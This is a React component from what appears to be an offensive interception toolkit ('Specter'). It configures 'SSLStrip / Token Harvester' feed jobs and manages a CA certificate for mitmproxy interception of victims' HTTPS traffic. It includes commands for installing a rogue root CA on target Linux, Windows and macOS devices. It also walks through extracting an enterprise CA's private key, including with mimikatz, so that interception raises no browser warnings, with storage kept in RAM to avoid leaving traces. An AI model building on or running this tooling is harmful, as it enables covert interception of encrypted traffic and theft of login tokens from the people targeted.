/**
 * feedtable.jsx — Feed module configurator + CA Certificate management panel.
 *
 * CA panel features:
 *   Generate tab — create a real X.509 v3 CA cert in-app (4096-bit RSA,
 *                  SHA-256, CA:true, configurable CN/O/country/validity),
 *                  then download the .crt for target installation.
 *   Upload tab   — bring your own cert + key PEM files.
 *   Status bar   — shows whether a CA is currently active.
 *   Remove       — wipes the cert from RAM storage and Settings.
 *
 * The app works without any CA cert configured. mitmproxy falls back to its
 * built-in self-signed CA — HTTPS interception still works but the victim's
 * browser will show a certificate warning.
 */
import React, { useState, useEffect, useCallback } from 'react';
import Form from '@rjsf/core';
import validator from '@rjsf/validator-ajv8';
import { api } from './api.js';

// ── Helpers ───────────────────────────────────────────────────────────────────

async function _csrfToken() {
  const res = await fetch('/auth/csrf-token', { credentials: 'same-origin' });
  return (await res.json()).token;
}

// ── CA Certificate Panel ──────────────────────────────────────────────────────

function CACertPanel() {
  const [status,    setStatus]    = useState(null);
  const [tab,       setTab]       = useState('generate');
  const [busy,      setBusy]      = useState(false);
  const [message,   setMessage]   = useState(null);    // { text, ok }
  const [generated, setGenerated] = useState(null);    // { cert_pem, cn, days }

  // Generate form
  const [cn,      setCn]      = useState('Specter Operator CA');
  const [org,     setOrg]     = useState('Red Team');
  const [country, setCountry] = useState('US');
  const [days,    setDays]    = useState('825');

  // Upload form
  const [certFile, setCertFile] = useState(null);
  const [keyFile,  setKeyFile]  = useState(null);

  const loadStatus = useCallback(async () => {
    try {
      const res = await fetch('/api/ca-cert', { credentials: 'same-origin' });
      if (res.ok) setStatus(await res.json());
    } catch (_) {}
  }, []);

  useEffect(() => { loadStatus(); }, [loadStatus]);

  // ── Generate ──────────────────────────────────────────────────────────────
  const handleGenerate = async (e) => {
    e.preventDefault();
    setBusy(true);
    setMessage(null);
    setGenerated(null);
    try {
      const token = await _csrfToken();
      const res   = await fetch('/api/ca-cert/generate', {
        method:  'POST',
        headers: { 'Content-Type': 'application/json', 'X-CSRFToken': token },
        credentials: 'same-origin',
        body: JSON.stringify({ cn, org, country, days: parseInt(days, 10) }),
      });
      const data = await res.json();
      if (res.ok) {
        setGenerated(data);
        setMessage({ text: `Certificate generated — CN: ${data.cn}, valid ${data.days} days.`, ok: true });
        loadStatus();
      } else {
        setMessage({ text: data.error || 'Generation failed.', ok: false });
      }
    } catch (err) {
      setMessage({ text: err.message, ok: false });
    } finally {
      setBusy(false);
    }
  };

  const downloadCert = () => {
    if (!generated?.cert_pem) return;
    const blob = new Blob([generated.cert_pem], { type: 'application/x-pem-file' });
    const url  = URL.createObjectURL(blob);
    const a    = document.createElement('a');
    a.href     = url;
    a.download = 'operator-ca.crt';
    a.click();
    URL.revokeObjectURL(url);
  };

  // ── Upload ────────────────────────────────────────────────────────────────
  const handleUpload = async (e) => {
    e.preventDefault();
    if (!certFile || !keyFile) {
      setMessage({ text: 'Select both a certificate and a key file.', ok: false });
      return;
    }
    setBusy(true);
    setMessage(null);
    try {
      const token = await _csrfToken();
      const form  = new FormData();
      form.append('cert', certFile);
      form.append('key',  keyFile);
      const res  = await fetch('/api/ca-cert', {
        method:  'POST',
        headers: { 'X-CSRFToken': token },
        credentials: 'same-origin',
        body: form,
      });
      const data = await res.json();
      if (res.ok) {
        setMessage({ text: 'CA certificate uploaded successfully.', ok: true });
        setCertFile(null);
        setKeyFile(null);
        loadStatus();
      } else {
        setMessage({ text: data.error || 'Upload failed.', ok: false });
      }
    } catch (err) {
      setMessage({ text: err.message, ok: false });
    } finally {
      setBusy(false);
    }
  };

  // ── Remove ────────────────────────────────────────────────────────────────
  const handleRemove = async () => {
    if (!window.confirm('Remove the configured CA certificate?')) return;
    setBusy(true);
    try {
      const token = await _csrfToken();
      await fetch('/api/ca-cert', {
        method:  'DELETE',
        headers: { 'X-CSRFToken': token },
        credentials: 'same-origin',
      });
      setMessage({ text: 'CA certificate removed.', ok: true });
      setGenerated(null);
      loadStatus();
    } catch (err) {
      setMessage({ text: err.message, ok: false });
    } finally {
      setBusy(false);
    }
  };

  return (
    <div className="ca-cert-panel">
      <div className="ca-cert-header">
        <span className="icon-lock ca-cert-icon" aria-hidden="true" />
        <strong>Operator CA Certificate</strong>
      </div>

      <p className="ca-cert-hint">
        Generate or upload a CA cert. Pre-install it on the target device so
        mitmproxy signs intercepted TLS sessions with no browser warning.
        <strong> The app works without a CA</strong> — HTTPS interception still
        works, but the victim sees a cert warning.
      </p>

      {/* Status bar */}
      {status && (
        <div className={`ca-cert-status ${status.configured ? 'ca-status-ok' : 'ca-status-none'}`}>
          <span className={status.configured ? 'icon-checkmark' : 'icon-warning'} aria-hidden="true" />
          {status.configured
            ? `Active — ${status.cert_path.split(/[\\/]/).pop()}`
            : 'No CA configured — mitmproxy default CA in use'}
          {status.configured && (
            <button
              className="btn-icon ca-cert-remove"
              onClick={handleRemove}
              disabled={busy}
              title="Remove CA certificate"
              aria-label="Remove CA certificate"
            >
              <span className="icon-cross" aria-hidden="true" />
            </button>
          )}
        </div>
      )}

      {/* Tab switcher */}
      <div className="ca-cert-tabs">
        {['generate', 'upload', 'enterprise'].map((t) => (
          <button
            key={t}
            className={`ca-tab-btn ${tab === t ? 'ca-tab-active' : ''}`}
            onClick={() => { setTab(t); setMessage(null); }}
          >
            {t === 'generate'   ? 'Generate New'
             : t === 'upload'   ? 'Upload Existing'
             :                    'Enterprise PKI'}
          </button>
        ))}
      </div>

      {/* ── Generate tab ── */}
      {tab === 'generate' && (
        <form className="ca-cert-form" onSubmit={handleGenerate}>
          <div className="form-group">
            <label htmlFor="ca-cn">Common Name (CN)</label>
            <input id="ca-cn" type="text" value={cn} required
              placeholder="Specter Operator CA"
              onChange={(e) => setCn(e.target.value)} />
          </div>
          <div className="form-group">
            <label htmlFor="ca-org">Organisation (O)</label>
            <input id="ca-org" type="text" value={org} required
              placeholder="Red Team"
              onChange={(e) => setOrg(e.target.value)} />
          </div>
          <div className="ca-cert-row">
            <div className="form-group">
              <label htmlFor="ca-country">Country (2-letter)</label>
              <input id="ca-country" type="text" value={country}
                maxLength={2} required placeholder="US"
                onChange={(e) => setCountry(e.target.value.toUpperCase())} />
            </div>
            <div className="form-group">
              <label htmlFor="ca-days">Valid for (days)</label>
              <input id="ca-days" type="number" value={days}
                min="1" max="1826" required
                onChange={(e) => setDays(e.target.value)} />
            </div>
          </div>

          {message && (
            <p className={`ca-cert-message ${message.ok ? 'ca-msg-ok' : 'form-error'}`} role="alert">
              {message.text}
            </p>
          )}

          <div className="ca-cert-actions">
            <button type="submit" className="btn-primary" disabled={busy}>
              {busy ? 'Generating…' : 'Generate CA Certificate'}
            </button>
            {generated && (
              <button type="button" className="btn-secondary" onClick={downloadCert}>
                <span className="icon-download" aria-hidden="true" /> Download .crt
              </button>
            )}
          </div>

          {/* Post-generation install instructions */}
          {generated && (
            <div className="ca-install-hint">
              <strong>Install on target device:</strong>
              <ul className="ca-install-steps">
                <li>
                  <strong>Linux:</strong>
                  <code>sudo cp operator-ca.crt /usr/local/share/ca-certificates/ &amp;&amp; sudo update-ca-certificates</code>
                </li>
                <li>
                  <strong>Windows (admin):</strong>
                  <code>certutil -addstore -f "ROOT" operator-ca.crt</code>
                </li>
                <li>
                  <strong>macOS:</strong>
                  <code>sudo security add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain operator-ca.crt</code>
                </li>
                <li>
                  <strong>Android:</strong> Settings → Security → Install from storage
                </li>
              </ul>
              <p className="ca-install-note">
                After installation, restart the SSLStrip / Token Harvester job for the new CA to take effect.
              </p>
            </div>
          )}
        </form>
      )}

      {/* ── Upload tab ── */}
      {tab === 'upload' && (
        <form className="ca-cert-form" onSubmit={handleUpload}>
          <div className="form-group">
            <label htmlFor="ca-cert-file">Certificate (.crt / .pem)</label>
            <input
              id="ca-cert-file" type="file" accept=".pem,.crt,.cer"
              className="ca-file-input"
              onChange={(e) => setCertFile(e.target.files[0] || null)}
            />
          </div>
          <div className="form-group">
            <label htmlFor="ca-key-file">Private Key (.key / .pem)</label>
            <input
              id="ca-key-file" type="file" accept=".pem,.key"
              className="ca-file-input"
              onChange={(e) => setKeyFile(e.target.files[0] || null)}
            />
          </div>

          {message && (
            <p className={`ca-cert-message ${message.ok ? 'ca-msg-ok' : 'form-error'}`} role="alert">
              {message.text}
            </p>
          )}

          <button type="submit" className="btn-primary"
            disabled={busy || !certFile || !keyFile}>
            {busy ? 'Uploading…' : 'Upload CA Certificate'}
          </button>
        </form>
      )}

      {/* ── Enterprise PKI tab ── */}
      {tab === 'enterprise' && (
        <div className="ca-enterprise-panel">
          <div className="ca-enterprise-header">
            <span className="icon-office ca-ent-icon" aria-hidden="true" />
            <strong>Enterprise / Internal PKI Import</strong>
          </div>
          <p className="ca-cert-hint">
            When you have domain admin or CA server access during an engagement,
            you can extract the organisation's internal CA certificate. Because
            this CA is <em>already trusted</em> on every corporate device, mitmproxy
            signs sessions with zero browser warnings — no cert installation needed.
          </p>

          <div className="ca-enterprise-steps">
            <div className="ca-ent-step">
              <span className="ca-ent-stepnum">1</span>
              <div>
                <strong>Extract the enterprise CA cert (Windows AD CS)</strong>
                <code>certutil -ca.cert enterprise-ca.crt</code>
                <span className="ca-ent-note">Run on the CA server or any domain-joined machine with domain admin.</span>
              </div>
            </div>
            <div className="ca-ent-step">
              <span className="ca-ent-stepnum">2</span>
              <div>
                <strong>Extract the private key (requires CA admin on the CA server)</strong>
                <code>{"# Export via MMC > Certificates > Personal > Right-click > All Tasks > Export"}</code>
                <code>{"# Or via mimikatz: crypto::capi  then  crypto::certificates /export"}</code>
                <span className="ca-ent-note">Key extraction requires direct access to the CA server and CA admin rights.</span>
              </div>
            </div>
            <div className="ca-ent-step">
              <span className="ca-ent-stepnum">3</span>
              <div>
                <strong>Upload both files using the Upload Existing tab</strong>
                <span className="ca-ent-note">
                  Specter stores them in RAM ({'/dev/shm'} on Linux) — no persistent
                  disk footprint. Restart the SSLStrip or Token Harvester job after
                  uploading for the CA to take effect.
                </span>
              </div>
            </div>
          </div>

          <div className="ca-ent-notice">
            <span className="icon-info" aria-hidden="true" />
            This workflow uses the target organisation's own CA — no cert needs to
            be installed on victim devices. All major browsers trust it unconditionally.
            Requires CA server access as part of the engagement.
          </div>

          <button
            className="btn-secondary"
            onClick={() => { setTab('upload'); setMessage(null); }}
          >
            <span className="icon-arrow-right" aria-hidden="true" /> Go to Upload
          </button>
        </div>
      )}
    </div>
  );
}

// ── Feed form ─────────────────────────────────────────────────────────────────

function FeedForm({ feed, onClose }) {
  const [busy,  setBusy]  = useState(false);
  const [error, setError] = useState(null);
  const [done,  setDone]  = useState(false);

  const handleSubmit = async ({ formData }) => {
    setBusy(true);
    setError(null);
    try {
      const cmdArgs = Object.values(formData).join(',');
      await api.createJob({
        name:    feed.title,
        cmdKey:  feed.cmdKey,
        cmdArgs,
        type:    'feed',
      });
      const jobs  = await api.getJobs();
      const match = jobs.find((j) => j.Name === feed.title && j.Enabled === 0);
      if (match) await api.activateJob(match.ID);
      setDone(true);
      setTimeout(onClose, 1200);
    } catch (err) {
      setError(err.message);
    } finally {
      setBusy(false);
    }
  };

  return (
    <div className="feed-form-card" role="dialog" aria-label={`Configure ${feed.title}`}>
      <div className="feed-form-header">
        <span className="feed-form-title">{feed.title}</span>
        <button className="btn-icon" onClick={onClose} aria-label="Close">
          <span className="icon-cross" aria-hidden="true" />
        </button>
      </div>

      {done ? (
        <p className="feed-form-success">
          <span className="icon-checkmark" aria-hidden="true" /> Job started!
        </p>
      ) : (
        <Form schema={feed} validator={validator} onSubmit={handleSubmit} disabled={busy}>
          {error && <p className="form-error" role="alert">{error}</p>}
          <button type="submit" className="btn-primary" disabled={busy}>
            {busy ? 'Starting…' : 'Start Feed'}
          </button>
        </Form>
      )}
    </div>
  );
}

function FeedCard({ feed, onOpen }) {
  return (
    <div className="feed-card" role="listitem">
      <span className="feed-card-title">{feed.title}</span>
      <button
        className="btn-primary btn-small"
        onClick={() => onOpen(feed)}
        aria-label={`Configure ${feed.title}`}
      >
        Configure
      </button>
    </div>
  );
}

// ── Main component ────────────────────────────────────────────────────────────

export default function FeedTable() {
  const [feeds,  setFeeds]  = useState([]);
  const [active, setActive] = useState(null);
  const [error,  setError]  = useState(null);

  useEffect(() => {
    fetch('/packages/feeds.json', { credentials: 'same-origin' })
      .then((r) => {
        if (!r.ok) throw new Error(`HTTP ${r.status}`);
        return r.json();
      })
      .then(setFeeds)
      .catch((err) => setError(err.message));
  }, []);

  if (error) {
    return (
      <div className="error-state small" role="alert">
        <p>Failed to load feeds: {error}</p>
      </div>
    );
  }

  return (
    <div className="feed-list" role="list" aria-label="Available feeds">
      <CACertPanel />
      <div className="feed-divider" role="separator" />

      {feeds.length === 0 && (
        <div className="empty-state small"><p>No feeds available.</p></div>
      )}
      {feeds.map((feed) => (
        <FeedCard key={feed.id} feed={feed} onOpen={setActive} />
      ))}

      {active && (
        <div className="modal-overlay" role="presentation">
          <FeedForm feed={active} onClose={() => setActive(null)} />
        </div>
      )}
    </div>
  );
}
